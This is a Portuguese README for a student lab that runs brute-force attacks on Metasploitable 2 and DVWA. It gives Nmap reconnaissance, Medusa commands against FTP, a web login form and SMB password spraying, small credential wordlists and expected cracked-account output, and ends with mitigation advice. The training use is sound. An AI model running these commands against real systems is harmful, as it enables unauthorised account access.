# 🛡️ Projeto: Ataques de Força Bruta com Medusa e Kali Linux

Este repositório documenta a execução prática de ataques de força bruta utilizando **Kali Linux**, **Medusa**, e ambientes vulneráveis como **Metasploitable 2** e **DVWA**, conforme proposto no desafio da DIO.

---

## 📌 1. Objetivo do Projeto

Demonstrar na prática:

* Ataques de força bruta em diferentes serviços (FTP, Web e SMB);
* Uso do Kali Linux e da ferramenta Medusa para auditoria de segurança;
* Documentação técnica estruturada;
* Identificação de vulnerabilidades e medidas de mitigação.

---

## 📌 2. Arquitetura do Ambiente

### **Máquinas Utilizadas**

| Máquina          | Função        | Sistema             | Notas                  |
| ---------------- | ------------- | ------------------- | ---------------------- |
| Kali Linux       | Atacante      | Debian-based        | Ferramentas de pentest |
| Metasploitable 2 | Alvo          | Ubuntu 8 vulnerável | FTP, SSH, SMB, DVWA... |
| DVWA             | Aplicação Web | PHP + MySQL         | Roda no Metasploitable |

### **Configuração de Rede (VirtualBox)**

```
Adaptador 1: Host-Only Adapter
Adaptador 2: (Opcional) NAT para atualizações
```

---

## 📌 3. Reconhecimento com Nmap

Antes de iniciar os ataques, identifique portas abertas e versões dos serviços.

### **Comando:**

```
nmap -sV -p- 192.168.56.101
```

### **Serviços relevantes encontrados:**

* Porta **21/tcp** – FTP
* Porta **80/tcp** – DVWA
* Porta **445/tcp** – SMB

---

## 📌 4. Wordlists Utilizadas

Crie a pasta `/wordlists` e adicione os seguintes arquivos:

### **wordlists/users.txt**

```
root
admin
msfadmin
user
```

### **wordlists/passwords.txt**

```
123456
password
msfadmin
admin
toor
```

---

## 📌 5. Cenário 1 – Ataque de Força Bruta em FTP

### **Comando:**

```
medusa -h 192.168.56.101 -u msfadmin -P wordlists/passwords.txt -M ftp
```

### **Resultado esperado:**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin
```

---

## 📌 6. Cenário 2 – Ataque Brute Force em Formulário Web (DVWA)

Certifique-se de que o DVWA está com "Security Level = Low".

### **Exemplo de requisição para mapear o formulário:**

```
curl -X POST -d "username=admin&password=test&Login=Login" http://192.168.56.101/dvwa/login.php
```

### **Comando Medusa:**

```
medusa -h 192.168.56.101 -M http -U wordlists/users.txt -P wordlists/passwords.txt \
-m DIR:/dvwa/login.php -m FORM:"username&password:Login" -m DENY:"Login failed"
```

---

## 📌 7. Cenário 3 – Password Spraying em SMB

Testando **uma senha válida** para **vários usuários**.

### **Comando:**

```
medusa -h 192.168.56.101 -U wordlists/users.txt -p msfadmin -M smbnt
```

### **Resultado esperado:**

```
ACCOUNT FOUND: [smbnt] User: msfadmin Password: msfadmin
```

---

## 📌 8. Evidências

Crie a pasta:

```
/images
```

Inclua:

* Prints dos comandos
* Telas do DVWA
* Tela do FTP logado
* Resultados do Medusa

---

## 📌 9. Medidas de Mitigação

Para evitar ataques reais:

* Implementar **política de bloqueio de tentativas** (Fail2ban)
* Utilizar **senhas fortes** e complexas
* Habilitar **autenticação multifator (MFA)**
* Restringir serviços vulneráveis como FTP e SMB
* Realizar **monitoramento de logs e alertas**
* Utilizar **IDS/IPS**

---

## 📌 10. Organização do Repositório

```
/Medusa-Bruteforce
    README.md
    /wordlists
        users.txt
        passwords.txt
    /images
```

---

## 📌 11. Referências

* Kali Linux (site oficial)
* Medusa Documentation
* DVWA Documentation
* Nmap Manual


